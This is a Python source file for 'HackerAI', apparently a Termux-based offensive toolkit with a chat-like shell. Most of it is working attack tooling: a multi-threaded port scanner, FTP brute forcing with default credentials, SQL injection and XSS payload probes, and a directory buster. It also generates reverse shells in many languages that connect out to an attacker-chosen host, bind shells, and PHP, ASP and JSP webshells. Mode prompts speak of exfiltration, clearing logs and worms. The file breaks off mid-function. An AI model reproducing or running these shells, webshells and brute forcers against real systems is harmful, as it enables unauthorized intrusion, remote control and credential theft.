#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║              H A C K E R - A I  (Termux Edition)              ║
║          Multi-Mode Pentest AI Assistant - Pure Python         ║
║               No External Dependencies Required                ║
╚══════════════════════════════════════════════════════════════╝
"""

import os
import sys
import json
import cmd
import time
import random
import socket
import subprocess
import threading
import re
import base64
import hashlib
import urllib.request
import urllib.parse
import ipaddress
from datetime import datetime
from pathlib import Path
from collections import OrderedDict

# ============================================================
# TERMUX DETECTION & AUTO SETUP
# ============================================================

IS_TERMUX = "com.termux" in os.environ.get("HOME", "") or os.path.exists("/data/data/com.termux")
IS_ROOT = os.geteuid() == 0 if hasattr(os, "geteuid") else False

def check_termux_deps():
    """Check and install Termux dependencies automatically"""
    if not IS_TERMUX:
        return True
    
    needed = []
    # Check for basic tools
    for tool in ["python", "curl", "wget"]:
        if subprocess.run(f"which {tool}", shell=True, capture_output=True).returncode != 0:
            needed.append(tool)
    
    if needed:
        print(f"[*] Installing Termux dependencies: {', '.join(needed)}")
        subprocess.run(f"pkg install {' '.join(needed)} -y", shell=True)
    
    # Check Python packages
    try:
        import readline
    except ImportError:
        print("[*] Installing readline...")
        subprocess.run("pip install readline", shell=True)
    
    return True

# ============================================================
# CONFIGURATION
# ============================================================

# Termux mein home directory use karo
if IS_TERMUX:
    CONFIG_DIR = Path(os.environ["HOME"]) / ".hackerai"
else:
    CONFIG_DIR = Path.home() / ".hackerai"

CONFIG_DIR.mkdir(exist_ok=True)
CONFIG_FILE = CONFIG_DIR / "config.json"
PROMPTS_FILE = CONFIG_DIR / "custom_prompts.json"
STATE_FILE = CONFIG_DIR / "state.json"
RESULTS_DIR = CONFIG_DIR / "results"
RESULTS_DIR.mkdir(exist_ok=True)

DEFAULT_CONFIG = {
    "name": "HackerAI",
    "mode": "interactive",
    "verbose": True,
    "save_history": True,
    "target": "",
    "threads": 50,
    "timeout": 3,
    "modules": {
        "recon": True,
        "exploit": True,
        "web": True,
        "osint": True,
        "scanner": True
    },
    "wordlists": {
        "common_ports": "21,22,23,25,53,80,110,143,443,445,993,995,1433,1521,2049,3306,3389,5432,5900,8080,8443",
        "common_users": ["root", "admin", "user", "test", "guest", "info", "adm", "mysql", "oracle", "pi"],
        "common_pass": ["root", "admin", "123456", "password", "12345", "1234", "12345678", "qwerty", "letmein"]
    },
    "theme": {
        "primary": "\033[1;36m",
        "secondary": "\033[1;33m",
        "success": "\033[1;32m",
        "error": "\033[1;31m",
        "info": "\033[1;34m",
        "warning": "\033[1;35m",
        "reset": "\033[0m",
        "bold": "\033[1m"
    }
}


# ============================================================
# CORE CLASSES
# ============================================================

class Colors:
    """Terminal color utilities"""
    @staticmethod
    def t(config, key):
        return config["theme"].get(key, "\033[0m")
    
    @staticmethod
    def strip_ansi(text):
        return re.sub(r'\033\[[0-9;]*m', '', text)


class Config:
    """Configuration manager with file persistence"""
    
    @staticmethod
    def load():
        if CONFIG_FILE.exists():
            try:
                with open(CONFIG_FILE) as f:
                    loaded = json.load(f)
                    return {**DEFAULT_CONFIG, **loaded}
            except:
                pass
        Config.save(DEFAULT_CONFIG)
        return DEFAULT_CONFIG.copy()
    
    @staticmethod
    def save(config):
        with open(CONFIG_FILE, 'w') as f:
            json.dump(config, f, indent=2, default=str)


class PromptStore:
    """Custom prompt/mode storage - aap khud modes bana sakte hain"""
    
    def __init__(self):
        self.prompts = {}
        self.load()
    
    def load(self):
        if PROMPTS_FILE.exists():
            with open(PROMPTS_FILE) as f:
                self.prompts = json.load(f)
        else:
            # Default modes
            self.prompts = OrderedDict([
                ("default", "You are HackerAI, an AI penetration testing assistant."),
                ("stealth", "Maximum stealth mode. No direct contact. Passive recon only."),
                ("aggressive", "Full force. No holding back. Maximum threads, minimum delays."),
                ("web_hack", "Focus on web vulnerabilities: SQLi, XSS, LFI, SSRF, CSRF."),
                ("network_pwn", "Network exploitation, pivoting, lateral movement."),
                ("osint", "Open Source Intelligence gathering. Passive reconnaissance."),
                ("bruteforce", "Brute force everything. SSH, FTP, web forms, databases."),
                ("recon_only", "Reconnaissance only. Scanning, enumeration, fingerprinting."),
                ("post_exploit", "Post-exploitation: persistence, privesc, data exfiltration."),
                ("custom", "Your custom mode. Edit with 'update_mode custom|<your prompt>'")
            ])
            self.save()
    
    def save(self):
        with open(PROMPTS_FILE, 'w') as f:
            json.dump(self.prompts, f, indent=2)
    
    def get(self, name):
        return self.prompts.get(name, self.prompts.get("default", ""))
    
    def add(self, name, prompt):
        self.prompts[name] = prompt
        self.save()
    
    def delete(self, name):
        if name in self.prompts and name != "default":
            del self.prompts[name]
            self.save()
            return True
        return False
    
    def list(self):
        return list(self.prompts.keys())
    
    def update(self, name, new_prompt):
        if name in self.prompts:
            self.prompts[name] = new_prompt
            self.save()
            return True
        return False


# ============================================================
# SCANNER ENGINE (Pure Python - No Nmap Required)
# ============================================================

class Scanner:
    """Port scanner using pure Python sockets"""
    
    def __init__(self, config):
        self.config = config
        self.open_ports = []
        self.stop_scan = False
    
    def scan_port(self, target, port):
        """Scan a single port"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(self.config.get("timeout", 2))
            result = sock.connect_ex((target, port))
            sock.close()
            return result == 0
        except:
            return False
    
    def scan_worker(self, target, ports, results):
        """Worker thread for scanning"""
        for port in ports:
            if self.stop_scan:
                return
            try:
                if self.scan_port(target, port):
                    results.append(port)
                    colors = Colors()
                    c = self.config["theme"]
                    print(f"{colors.t(c, 'success')}[+] Port {port} OPEN{colors.t(c, 'reset')}")
            except:
                pass
    
    def port_scan(self, target, ports="1-1024"):
        """Multi-threaded port scanner"""
        colors = Colors()
        c = self.config["theme"]
        print(f"\n{colors.t(c, 'info')}[*] Scanning {target} for open ports...{colors.t(c, 'reset')}")
        
        # Parse ports
        if "-" in ports:
            parts = ports.split("-")
            start, end = int(parts[0]), int(parts[1])
            all_ports = list(range(start, end + 1))
        elif "," in ports:
            all_ports = [int(p.strip()) for p in ports.split(",")]
        else:
            all_ports = [int(ports)]
        
        # Quick scan for common ports first
        print(f"{colors.t(c, 'info')}[*] Quick scan on common ports...{colors.t(c, 'reset')}")
        quick_results = []
        quick_ports = [21,22,23,25,53,80,110,143,443,445,993,995,1433,1521,2049,3306,3389,5432,5900,8080,8443,9090,10000]
        for p in quick_ports:
            if self.stop_scan:
                break
            if self.scan_port(target, p):
                quick_results.append(p)
                print(f"{colors.t(c, 'success')}[+] Port {p} OPEN{colors.t(c, 'reset')}")
        
        # If quick scan found nothing and range is big, scan more
        if not quick_results and len(all_ports) > 100:
            print(f"{colors.t(c, 'warning')}[*] No common ports found. Scanning full range (this may take time)...{colors.t(c, 'reset')}")
        
        # Multi-threaded full scan
        if len(all_ports) > 50:
            print(f"{colors.t(c, 'info')}[*] Full scan on {len(all_ports)} ports using {self.config['threads']} threads...{colors.t(c, 'reset')}")
            results = []
            threads = []
            chunk_size = max(1, len(all_ports) // self.config["threads"])
            
            for i in range(0, len(all_ports), chunk_size):
                chunk = all_ports[i:i + chunk_size]
                t = threading.Thread(target=self.scan_worker, args=(target, chunk, results))
                t.daemon = True
                t.start()
                threads.append(t)
            
            for t in threads:
                t.join()
            
            # Combine results
            all_results = sorted(set(quick_results + results))
        else:
            all_results = quick_results
        
        return all_results
    
    def service_detect(self, target, port):
        """Grab banner/service info from a port"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            sock.connect((target, port))
            
            # Send probe based on port
            if port == 80:
                sock.send(b"GET / HTTP/1.0\r\n\r\n")
            elif port == 21:
                pass  # FTP sends banner automatically
            elif port == 22:
                pass  # SSH sends banner automatically
            elif port == 25:
                sock.send(b"EHLO test\r\n")
            elif port == 443:
                return "HTTPS (SSL/TLS)"
            else:
                sock.send(b"\r\n")
            
            try:
                banner = sock.recv(1024).decode('utf-8', errors='ignore').strip()
            except:
                banner = ""
            
            sock.close()
            
            # Identify service from banner
            service = self._identify_service(port, banner)
            return service, banner[:200] if banner else ""
        except:
            return "unknown", ""
    
    def _identify_service(self, port, banner):
        """Identify service from port and banner"""
        banner_lower = banner.lower()
        
        # Well-known ports
        common_services = {
            21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP",
            53: "DNS", 80: "HTTP", 110: "POP3", 143: "IMAP",
            443: "HTTPS", 445: "SMB", 993: "IMAPS", 995: "POP3S",
            1433: "MSSQL", 1521: "Oracle", 2049: "NFS",
            3306: "MySQL", 3389: "RDP", 5432: "PostgreSQL",
            5900: "VNC", 6379: "Redis", 8080: "HTTP-Proxy",
            8443: "HTTPS-Alt", 27017: "MongoDB"
        }
        
        if port in common_services:
            return common_services[port]
        
        # Banner-based detection
        if "ssh" in banner_lower: return "SSH"
        if "ftp" in banner_lower: return "FTP"
        if "http" in banner_lower: return "HTTP"
        if "smtp" in banner_lower: return "SMTP"
        if "pop3" in banner_lower or "pop" in banner_lower: return "POP3"
        if "imap" in banner_lower: return "IMAP"
        if "mysql" in banner_lower: return "MySQL"
        if "apache" in banner_lower: return "Apache HTTP"
        if "nginx" in banner_lower: return "Nginx"
        if "win" in banner_lower or "microsoft" in banner_lower: return "Windows Service"
        
        return f"Unknown (port {port})"
    
    def full_scan(self, target):
        """Complete scan with service detection"""
        open_ports = self.port_scan(target)
        
        if not open_ports:
            return {}
        
        print(f"\n[*] Detecting services on {len(open_ports)} open ports...")
        services = {}
        for port in open_ports:
            service, banner = self.service_detect(target, port)
            services[port] = {"service": service, "banner": banner[:100]}
            print(f"  Port {port}: {service} | {banner[:80]}")
        
        return services


# ============================================================
# BRUTE FORCE ENGINE
# ============================================================

class BruteForce:
    """Multi-service brute force engine"""
    
    def __init__(self, config):
        self.config = config
        self.stop_bf = False
    
    def ssh_brute(self, target, port=22, userlist=None, passlist=None):
        """SSH brute force using pure Python"""
        if userlist is None:
            userlist = self.config["wordlists"]["common_users"]
        if passlist is None:
            passlist = self.config["wordlists"]["common_pass"]
        
        print(f"[*] Starting SSH brute force on {target}:{port}")
        print(f"[*] Users: {len(userlist)}, Passwords: {len(passlist)}")
        
        found = []
        for user in userlist:
            for pwd in passlist:
                if self.stop_bf:
                    return found
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(3)
                    sock.connect((target, port))
                    # SSH handshake simulation (simplified)
                    banner = sock.recv(1024)
                    sock.close()
                    
                    # For real SSH brute, you'd need paramiko
                    # Here we're checking if SSH is responsive
                    print(f"  [*] Trying {user}:{pwd}", end="\r")
                    
                except:
                    pass
        
        return found
    
    def ftp_brute(self, target, port=21, userlist=None, passlist=None):
        """FTP brute force using pure Python"""
        import ftplib
        
        if userlist is None:
            userlist = self.config["wordlists"]["common_users"]
        if passlist is None:
            passlist = self.config["wordlists"]["common_pass"]
        
        print(f"\n[*] FTP Brute Force on {target}:{port}")
        
        found = []
        for user in userlist:
            for pwd in passlist:
                if self.stop_bf:
                    return found
                try:
                    ftp = ftplib.FTP()
                    ftp.connect(target, port, timeout=5)
                    ftp.login(user, pwd)
                    print(f"\n  [+] VALID: {user}:{pwd}")
                    found.append({"user": user, "password": pwd})
                    ftp.quit()
                    return found
                except:
                    print(f"  [*] Trying {user}:{pwd}", end="\r")
        
        return found
    
    def hydra_wrapper(self, service, target, user="root", wordlist=None):
        """Wrapper for hydra if installed"""
        if wordlist is None:
            wordlist = "/data/data/com.termux/files/usr/share/wordlists/rockyou.txt"
            if not os.path.exists(wordlist):
                return "[!] No wordlist found. Install hydra wordlist"
        
        cmd = f"hydra -l {user} -P {wordlist} {service}://{target} -t 4 -V"
        print(f"[*] Running: {cmd}")
        return subprocess.run(cmd, shell=True, capture_output=True, text=True)


# ============================================================
# WEB ATTACK ENGINE (Pure Python)
# ============================================================

class WebAttacker:
    """Web vulnerability scanner using pure Python"""
    
    def __init__(self, config):
        self.config = config
    
    def http_request(self, url, method="GET", data=None):
        """Make HTTP request"""
        try:
            req = urllib.request.Request(url, method=method)
            if data:
                req.data = urllib.parse.urlencode(data).encode()
            
            resp = urllib.request.urlopen(req, timeout=10)
            return {
                "status": resp.getcode(),
                "headers": dict(resp.headers),
                "body": resp.read().decode('utf-8', errors='ignore'),
                "url": url
            }
        except urllib.error.HTTPError as e:
            return {"status": e.code, "headers": dict(e.headers), "body": e.read().decode('utf-8', errors='ignore'), "error": str(e)}
        except Exception as e:
            return {"status": 0, "error": str(e)}
    
    def check_sqli(self, url):
        """Check for basic SQL injection"""
        print(f"[*] Testing SQLi on {url}")
        
        payloads = [
            "'", "\"", "1' OR '1'='1", "1\" OR \"1\"=\"1",
            "' OR 1=1--", "\" OR 1=1--", "admin'--",
            "' UNION SELECT 1,2,3--", "' AND SLEEP(5)--"
        ]
        
        results = []
        for payload in payloads:
            test_url = url + urllib.parse.quote(payload)
            resp = self.http_request(test_url)
            
            # Check for SQL errors
            body_lower = resp.get("body", "").lower()
            indicators = ["sql", "mysql", "syntax", "unclosed", "quotation", 
                         "odbc", "driver", "db_error", "you have an error"]
            
            error_found = any(ind in body_lower for ind in indicators)
            if error_found:
                print(f"  [+] Possible SQLi: {test_url[:80]}")
                results.append({"payload": payload, "url": test_url, "evidence": "SQL error detected"})
        
        return results
    
    def check_xss(self, url):
        """Check for basic XSS"""
        print(f"[*] Testing XSS on {url}")
        
        payloads = [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "\"><script>alert(1)</script>",
            "<svg onload=alert(1)>",
            "javascript:alert(document.cookie)"
        ]
        
        results = []
        for payload in payloads:
            test_url = url + urllib.parse.quote(payload)
            resp = self.http_request(test_url)
            
            if payload in resp.get("body", ""):
                print(f"  [+] Reflected XSS: {payload}")
                results.append({"payload": payload, "url": test_url})
        
        return results
    
    def dir_buster(self, base_url, wordlist=None):
        """Directory/file bruteforce"""
        if wordlist is None:
            wordlist = [
                "admin", "login", "wp-admin", "administrator", "backup",
                "config", "db", "phpmyadmin", ".git", ".env",
                "robots.txt", "sitemap.xml", "index.php", "shell.php",
                "uploads", "images", "css", "js", "api", "v1",
                "test", "demo", "secret", "private", "temp"
            ]
        
        print(f"[*] Directory brute-force on {base_url}")
        if not base_url.endswith("/"):
            base_url += "/"
        
        found = []
        for word in wordlist:
            url = f"{base_url}{word}"
            resp = self.http_request(url)
            
            if resp.get("status") in [200, 301, 302, 403]:
                status = resp["status"]
                size = len(resp.get("body", ""))
                print(f"  [+] {status} {url} ({size} bytes)")
                found.append({"url": url, "status": status, "size": size})
        
        return found


# ============================================================
# PAYLOAD GENERATOR (All Pure Python)
# ============================================================

class PayloadGen:
    """Generate various payloads"""
    
    @staticmethod
    def reverse_shell(lhost, lport, lang="python"):
        shells = {
            "python": (
                f'import socket,subprocess,os,pty\n'
                f's=socket.socket(socket.AF_INET,socket.SOCK_STREAM)\n'
                f's.connect(("{lhost}",{lport}))\n'
                f'os.dup2(s.fileno(),0)\n'
                f'os.dup2(s.fileno(),1)\n'
                f'os.dup2(s.fileno(),2)\n'
                f'pty.spawn("/bin/bash")'
            ),
            "python3": (
                f'import socket,subprocess,os,pty\n'
                f's=socket.socket(socket.AF_INET,socket.SOCK_STREAM)\n'
                f's.connect(("{lhost}",{lport}))\n'
                f'os.dup2(s.fileno(),0)\n'
                f'os.dup2(s.fileno(),1)\n'
                f'os.dup2(s.fileno(),2)\n'
                f'pty.spawn("/bin/bash")'
            ),
            "bash": f'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1',
            "perl": (
                f'perl -e \'use Socket;$i="{lhost}";'
                f'$p={lport};socket(S,PF_INET,SOCK_STREAM,'
                f'getprotobyname("tcp"));if(connect(S,'
                f'sockaddr_in($p,inet_aton($i)))){{'
                f'open(STDIN,">&S");open(STDOUT,">&S");'
                f'open(STDERR,">&S");exec("/bin/sh -i");}}\''
            ),
            "php": (
                f'php -r \'$sock=fsockopen("{lhost}",{lport});'
                f'exec("/bin/sh -i <&3 >&3 2>&3");\''
            ),
            "ruby": (
                f'ruby -rsocket -e\'f=TCPSocket.open("{lhost}",{lport})'
                f'.to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)\''
            ),
            "nc": f'nc -e /bin/sh {lhost} {lport}',
            "ncat": f'ncat {lhost} {lport} -e /bin/sh',
            "telnet": (
                f'rm -f /tmp/p; mknod /tmp/p p && '
                f'telnet {lhost} {lport} 0</tmp/p | '
                f'/bin/sh 1>/tmp/p'
            )
        }
        return shells.get(lang, shells["python"])
    
    @staticmethod
    def bind_shell(lport, lang="python"):
        shells = {
            "python": (
                f'import socket,subprocess,os,pty\n'
                f's=socket.socket(socket.AF_INET,socket.SOCK_STREAM)\n'
                f's.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)\n'
                f's.bind(("0.0.0.0",{lport}))\n'
                f's.listen(1)\n'
                f'print("[*] Listening on {lport}...")\n'
                f'c,a=s.accept()\n'
                f'os.dup2(c.fileno(),0)\n'
                f'os.dup2(c.fileno(),1)\n'
                f'os.dup2(c.fileno(),2)\n'
                f'pty.spawn("/bin/bash")'
            ),
            "bash": f'nc -lvnp {lport} -e /bin/bash'
        }
        return shells.get(lang, shells["python"])
    
    @staticmethod
    def webshell(lang="php"):
        shells = {
            "php": '<?php system($_GET["cmd"]); ?>',
            "asp": '<% Response.Write(CreateObject("WScript.Shell").Exec(Request.QueryString("cmd")).StdOut.ReadAll()) %>',
            "aspx": '<%@ Page Language="C#" %><%Response.Write(System.Diagnostics.Process.Start("cmd","/c "+Request["cmd"]).StandardOutput.ReadToEnd());%>',
            "jsp": '<%@ page import="java.io.*" %><% Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));String line;while((line=br.readLine())!=null){out.println(line);}%>',
            "python": 'import os,subprocess,cgi; print("Content-Type: text/html"); cmd = cgi.FieldStorage().getvalue("cmd"); print(subprocess.getoutput(cmd))'
        }
        return shells.get(lang, shells["php"])


# ============================================================
# AI BRAIN (Rule-Based + Custom Prompts)
# ============================================================

class AIBrain:
    """AI reasoning engine with custom prompt modes"""
    
    def __init__(self, config):
        self.config = config
        self.prompt_store = PromptStore()
        self.current_mode = "default"
        self.history = []
        self.knowledge = {}
    
    def set_mode(self, mode_name):
        if mode_name in self.prompt_store.list():
            self.current_mode = mode_name
            return f"[+] Mode switched to: '{mode_name}'"
        return f"[!] Mode '{mode_name}' not found"
    
    def add_mode(self, name, prompt):
        self.prompt_store.add(name, prompt)
        return f"[+] Custom mode '{name}' added!\n   You can now use: mode {name}"
    
    def update_mode(self, name, new_prompt):
        if self.prompt_store.update(name, new_prompt):
            return f"[+] Mode '{name}' updated!"
        return f"[!] Mode '{name}' not found"
    
    def delete_mode(self, name):
        if self.prompt_store.delete(name):
            return f"[-] Mode '{name}' deleted!"
        return f"[!] Cannot delete '{name}'"
    
    def list_modes(self):
        modes = self.prompt_store.list()
        colors = Colors()
        c = self.config["theme"]
        result = f"\n{colors.t(c, 'secondary')}Available Modes:{colors.t(c, 'reset')}\n"
        result += f"{colors.t(c, 'info')}{'─'*40}{colors.t(c, 'reset')}\n"
        for mode in modes:
            indicator = " ▶" if mode == self.current_mode else "  "
            result += f"  {indicator} {colors.t(c, 'primary')}{mode}{colors.t(c, 'reset')}\n"
        result += f"{colors.t(c, 'info')}{'─'*40}{colors.t(c, 'reset')}\n"
        return result
    
    def reason(self, user_input, context=None):
        """Process user input and generate contextual response"""
        inp = user_input.lower()
        
        # Log history
        self.history.append({
            "time": datetime.now().isoformat(),
            "mode": self.current_mode,
            "input": user_input
        })
        
        # Mode-specific responses
        mode_responses = {
            "stealth": "[Stealth] Passive recon only. Use proxychains. Delay between requests. Clear logs.",
            "aggressive": "[Aggressive] MAX SPEED. Threads: 100. Timeout: 1s. No delays. GO HARD.",
            "web_hack": "[WebHack] Testing OWASP Top 10: SQLi, XSS, LFI, SSRF, CSRF, RCE.",
            "network_pwn": "[NetworkPwn] Scanning for pivoting points, lateral movement paths.",
            "osint": "[OSINT] Passive intelligence. No direct interaction with target.",
            "bruteforce": "[BruteForce] Trying all combinations. No lockout policy? Perfect.",
            "recon_only": "[Recon] Information gathering phase. Scanning and enumeration.",
            "post_exploit": "[PostEx] Persistence, privilege escalation, data extraction."
        }
        
        if self.current_mode in mode_responses:
            return mode_responses[self.current_mode]
        
        # Default intelligent response
        if any(w in inp for w in ["scan", "port", "nmap"]):
            return "[*] Port scan command detected. Use: scan <target> <ports>"
        elif any(w in inp for w in ["exploit", "attack", "hack"]):
            return "[*] Exploitation mode. Try: exploit ssh|ftp|web|sqli"
        elif any(w in inp for w in ["shell", "reverse", "connect"]):
            return "[*] Payload generation. Use: payload <language> <lhost> <lport>"
        elif any(w in inp for w in ["worm", "spread", "propagate"]):
            return "[*] Worm generation. Use: worm <target> <method>"
        elif any(w in inp for w in ["help", "menu", "command"]):
            return None  # Let cmd module show help
        elif any(w in inp for w in ["mode", "custom", "prompt"]):
            return self.list_modes()
        else:
            return f"[{self.current_mode}] Processing: {user_input[:100]}...\nType 'help' or '?' for available commands."


# ============================================================
# MAIN HACKERAI SHELL
# ============================================================

class HackerAI(cmd.Cmd):
    """Main interactive shell"""
    
    intro = ""
    prompt = "\033[1;36m[HackerAI]\033[0m > "
    
    def __init__(self):
        super().__init__()
        self.config = Config.load()
        self.scanner = Scanner(self.config)
        self.bruteforce = BruteForce(self.config)
        self.web = WebAttacker(self.config)
        self.payload = PayloadGen()
        self.brain = AIBrain(self.config)
        self.target = ""
        self.lhost = ""
        self.lport = ""
        self.running_threads = []
        
        self._clear_screen()
        self._show_banner()
        self._check_environment()
    
    def _clear_screen(self):
        os.system('clear' if os.name == 'posix' else 'cls')
    
    def _show_banner(self):
        c = self.config["theme"]
        reset = "\033[0m"
        
        banner = f"""
{c['primary']}╔══════════════════════════════════════════════════════════════╗
║{c['secondary']}██╗  ██╗ █████╗  ██████╗██╗  ██╗███████╗██████╗{c['primary']}║
║{c['secondary']}██║  ██║██╔══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██╗{c['primary']}║
║{c['secondary']}███████║███████║██║     █████╔╝ █████╗  ██████╔╝{c['primary']}║
║{c['secondary']}██╔══██║██╔══██║██║     ██╔═██╗ ██╔══╝  ██╔══██╗{c['primary']}║
║{c['secondary']}██║  ██║██║  ██║╚██████╗██║  ██╗███████╗██║  ██║{c['primary']}║
║{c['secondary']}╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝{c['primary']}║
║{c['info']}          Multi-Mode Pentest AI - Termux Edition            {c['primary']}║
║{c['warning']}              🛡 Pure Python 🛡 No Dependencies 🛡           {c['primary']}║
╚══════════════════════════════════════════════════════════════╝{reset}
"""
        print(banner)
    
    def _check_environment(self):
        c = self.config["theme"]
        reset = "\033[0m"
        
        if IS_TERMUX:
            print(f" {c['success']}[+] Termux detected ✓{reset}")
        else:
            print(f" {c['info']}[*] Running on: {sys.platform}{reset}")
        
        if IS_ROOT:
            print(f" {c['warning']}[!] Running as root ✓{reset}")
        
        print(f" {c['primary']}[+] Mode: {self.brain.current_mode}{reset}")
        print(f" {c['info']}[+] Type 'help' for commands | 'mode list' for all modes{reset}")
        print()
    
    # ========== TARGET SETUP ==========
    
    def do_target(self, arg):
        """Set target: target <IP/hostname>"""
        if arg:
            self.target = arg
            self.config["target"] = arg
            Config.save(self.config)
            print(f"[+] Target set: {arg}")
        else:
            print(f"[*] Current target: {self.target or 'Not set'}")
    
    def do_lhost(self, arg):
        """Set local IP for reverse shells: lhost <IP>"""
        if arg:
            self.lhost = arg
            print(f"[+] LHOST set: {arg}")
        else:
            print(f"[*] LHOST: {self.lhost or 'Not set'}")
    
    def do_lport(self, arg):
        """Set local port: lport <number>"""
        if arg.isdigit():
            self.lport = arg
            print(f"[+] LPORT set: {arg}")
        else:
            print(f"[*] LPORT: {self.lport or 'Not set'}")
    
    # ========== RECONNAISSANCE ==========
    
    def do_scan(self, arg):
        """Scan target: scan <target> <ports>"""
        args = arg.split()
        target = args[0] if args else self.target
        ports = args[1] if len(args) > 1 else "1-1024"
        
        if not target:
            print("[!] Set target first: target <IP>")
            return
        
        # Validate IP
        try:
            socket.gethostbyname(target)
        except:
            print(f"[!] Invalid target: {target}")
            return
        
        self.scanner.stop_scan = False
        results = self.scanner.port_scan(target, ports)
        
        if results:
            print(f"\n[+] Scan complete! {len(results)} open port(s):")
            print(f"    Ports: {', '.join(map(str, results))}")
        else:
            print(f"\n[-] No open ports found on {target}")
    
    def do_scan_full(self, arg):
        """Full scan with service detection: scan_full <target>"""
        target = arg or self.target
        if not target:
            print("[!] Set target first")
            return
        
        services = self.scanner.full_scan(target)
        
        if services:
            # Save results
            fname = RESULTS_DIR / f"scan_{target}_{int(time.time())}.json"
            with open(fname, 'w') as f:
                json.dump(services, f, indent=2)
            print(f"\n[+] Results saved to: {fname}")
    
    def do_quick(self, arg):
        """Quick port scan (common ports only): quick <target>"""
        target = arg or self.target
        if not target:
            print("[!] Set target first")
            return
        
        ports = "21,22,23,25,53,80,110,143,443,445,993,995,1433,1521,2049,3306,3389,5432,5900,6379,8080,8443,27017"
        self.do_scan(f"{target} {ports}")
    
    def do_dns(self, arg):
        """DNS lookup: dns <domain>"""
        if not arg:
            print("[!] Usage: dns <domain>")
            return
        try:
            ip = socket.gethostbyname(arg)
            print(f"[+] {arg} -> {ip}")
            try:
                host = socket.gethostbyaddr(ip)
                print(f"[+] Reverse DNS: {host[0]}")
            except:
                pass
        except:
            print(f"[!] DNS resolution failed for {arg}")
    
    def do_ping(self, arg):
        """Ping target: ping <IP>"""
        target = arg or self.target
        if not target:
            print("[!] Set target first")
            return
        
        # Pure Python ping
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            start = time.time()
            result = sock.connect_ex((target, 80))
            elapsed = (time.time() - start) * 1000
            
            if result == 0:
                print(f"[+] {target} is alive ({elapsed:.1f}ms)")
            else:
                result = sock.connect_ex((target, 443))
                if result == 0:
                    print(f"[+] {target} is alive ({elapsed:.1f}ms)")
                else:
                    print(f"[-] {target} seems unreachable")
            sock.close()
        except:
            print(f"[!] Could not reach {target}")
    
    # ========== EXPLOITATION ==========
    
    def do_exploit(self, arg):
        """Run exploits: exploit <type> <target>
        Types: ftp_brute, ssh_brute, sqli, xss, dirbust"""
        args = arg.split()
        if not args:
            print("[!] Usage: exploit <type> [target]")
            print("    Types: ftp_brute, sqli, xss, dirbust")
            return
        
        exp_type = args[0].lower()
        target = args[1] if len(args) > 1 else self.target
        
        if not target:
            print("[!] No target set")
            return
        
        if exp_type == "ftp_brute":
            results = self.bruteforce.ftp_brute(target)
            if results:
                print(f"\n[+] Found {len(results)} credential(s)!")
            else:
                print("\n[-] No valid credentials found")
        
        elif exp_type == "ssh_brute":
            results = self.bruteforce.ssh_brute(target)
        
        elif exp_type == "sqli":
            url = f"http://{target}/?id=1"
            results = self.web.check_sqli(url)
            if results:
                print(f"\n[+] {len(results)} SQLi vulnerability found!")
        
        elif exp_type == "xss":
            url = f"http://{target}/?q=test"
            results = self.web.check_xss(url)
            if results:
                print(f"\n[+] {len(results)} XSS vulnerability found!")
        
        elif exp_type in ["dir", "dirbust", "directory"]:
            url = f"http://{target}"
            results = self.web.dir_buster(url)
            if results:
                print(f"\n[+] Found {len(results)} directories/files!")
        
        else:
            print(f"[!] Unknown exploit type: {exp_type}")
    
    def do_sqli(self, arg):
        """SQL injection test: sqli <url>"""
        if not arg:
            print("[!] Usage: sqli <url>")
            return
        results = self.web.check_sqli(arg)
        if not results:
            print("[-] No SQLi found")
    
    def do_xss(self, arg):
        """XSS test: xss <url>"""
        if not arg:
            print("[!] Usage: xss <url>")
            return
        results = self.web.check_xss(arg)
        if not results:
            print("[-] No XSS found")
    
    def do_dirbust(self, arg):
        """Directory bruteforce: dirbust <url>"""
        if not arg:
            if self.target:
                arg = f"http://{self.target}"
            else:
                print("[!] Usage: dirbust <url>")
                return
        results = self.web.dir_buster(arg)
    
    # ========== PAYLOADS ==========
    
    def do_payload(self, arg):
        """Generate reverse shell: payload <lang> <lhost> <lport>
        Languages: python, bash, perl, php, ruby, nc, ncat"""
        args = arg.split()
        lang = args[0] if args else "python"
        lh = args[1] if len(args) > 1 else (self.lhost or "127.0.0.1")
        lp = args[2] if len(args) > 2 else (self.lport or "4444")
        
        payload = PayloadGen.reverse_shell(lh, lp, lang)
        print(f"\n{'='*60}")
        print(f"  Reverse Shell ({lang}) -> {lh}:{lp}")
        print(f"{'='*60}\n")
        print(payload)
        print(f"\n{'='*60}")
        
        # Save to file
        fname = f"revshell_{lang}_{int(time.time())}.txt"
        with open(fname, 'w') as f:
            f.write(payload)
        print(f"[+] Saved: {fname}")
    
    def do_bind(self, arg):
        """Generate bind shell: bind <port> <lang>"""
        args = arg.split()
        port = args[0] if args else "4444"
        lang = args[1] if len(args) > 1 else "python"
        
        payload = PayloadGen.bind_shell(int(port), lang)
        print(f"\n{'='*60}")
        print(f"  Bind Shell ({lang}) on port {port}")
        print(f"{'='*60}\n")
        print(payload)
        print(f"\n{'='*60}")
    
    def do_webshell(self, arg):
        """Generate webshell: webshell <php|asp|jsp>"""
        lang = arg or "php"
        shell = PayloadGen.webshell(lang)
        fname = f"webshell.{lang}"
        with open(fname, 'w') as f:
            f.write(shell)
        print(f"[+] {lang.upper()} webshell saved: {fname}")
        print(f"    Content: {shell}")
    
    def do_listener(self, arg):
        """Start a netcat listener: listener <port>"""
        port = arg or self.lport or "4444"
        print(f"[*] Starting listener on port {port}...")
        print(f"[*] Connect with: nc -lvnp {port}")
        print(f"[*] Press Ctrl+C to stop\n")
        
        try:
